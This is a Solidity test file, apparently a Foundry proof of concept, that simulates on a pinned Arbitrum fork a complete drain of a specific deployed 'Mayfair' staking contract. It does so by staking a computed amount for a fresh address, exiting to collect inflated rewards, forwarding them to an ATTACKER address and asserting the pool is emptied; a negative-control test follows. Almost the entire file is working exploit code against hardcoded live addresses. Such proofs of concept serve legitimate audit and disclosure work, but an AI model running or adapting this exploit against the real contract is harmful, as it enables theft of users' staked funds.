// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;
interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function label(address, string calldata) external;
}
interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IMayfairStaking {
    function stake(uint256 pid, uint256 amount, address stakeFor, address delegatee) external;
    function exit(uint256 pid) external;
    function rewardPerToken(uint256 pid) external view returns (uint256);
    function depositedAmount(uint256 pid) external view returns (uint256);
    function paused() external view returns (bool);
    function owner() external view returns (address);
    function mayfair() external view returns (address);
    function earned(uint256 pid, address account) external view returns (uint256);
}
contract DryRunTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant MAY = 0xF9DF075716B2D9B95616341DC6bC64c85e56645c;
    address constant OLD = 0x5F54638dade598B9c478EcaB330C3E62861d00C1;
    address constant HOLDER = 0xa9A22eF391E6E9B3eFb4D9210e13F327662a23c4;
    address constant ATTACKER = address(0x00000000000000000000000000000000000A11cE);
    address constant FRESH = address(0x000000000000000000000000000000000000b0b0);
    event log_named_uint(string key, uint256 val);
    function testDryRun_FullDrainAtPin() public {
        require(block.chainid == 42161, "chain");
        require(keccak256(OLD.code) == 0x4eda7a99effefa862771ad2016c6a1f224db031462b2cf0ecb1f03d9ab16a6d3, "codehash");
        require(!IMayfairStaking(OLD).paused(), "paused");
        uint256 pool = IERC20(MAY).balanceOf(OLD);
        uint256 rpt = IMayfairStaking(OLD).rewardPerToken(0);
        emit log_named_uint("pool_before", pool);
        emit log_named_uint("rpt", rpt);
        uint256 stakeAmt = (pool * 1e18) / rpt;
        vm.prank(HOLDER); IERC20(MAY).transfer(ATTACKER, 200e18);
        uint256 startBal = IERC20(MAY).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(MAY).approve(OLD, type(uint256).max);
        IMayfairStaking(OLD).stake(0, stakeAmt, FRESH, address(0));
        vm.stopPrank();
        emit log_named_uint("fresh_earned", IMayfairStaking(OLD).earned(0, FRESH));
        vm.prank(FRESH); IMayfairStaking(OLD).exit(0);
        uint256 freshBal = IERC20(MAY).balanceOf(FRESH);
        vm.prank(FRESH); IERC20(MAY).transfer(ATTACKER, freshBal);
        uint256 endBal = IERC20(MAY).balanceOf(ATTACKER);
        emit log_named_uint("net_profit_wei", endBal - startBal);
        emit log_named_uint("pool_after", IERC20(MAY).balanceOf(OLD));
        require(endBal > startBal, "no profit");
        require(IERC20(MAY).balanceOf(OLD) == 1, "pool not drained");
        (bool ok, bytes memory data) = 0xC4cB50b2Ad4bEbB59d7ebe3cbEA9a747725c613C.staticcall(abi.encodeWithSignature("liquidity()"));
        require(ok && abi.decode(data, (uint128)) == 0, "MAY pool liquidity changed");
        emit log_named_uint("MAY_pool_liquidity", 0);
        emit log_named_uint("realizable_usd", 0);
    }
    function testDryRun_NegativeControl() public {
        address fresh = address(0x000000000000000000000000000000000000dEaD);
        uint256 poolBefore = IERC20(MAY).balanceOf(OLD);
        require(IMayfairStaking(OLD).earned(0, fresh) == 0, "fresh earned nonzero");
        (bool ok,) = OLD.call(abi.encodeWithSignature("stake(uint256,uint256,address,address)", 0, 0, fresh, address(0)));
        require(!ok, "zero stake should revert");
        emit log_named_uint("fresh_earned", 0);
        emit log_named_uint("pool_unchanged", IERC20(MAY).balanceOf(OLD) - poolBefore);
    }
}
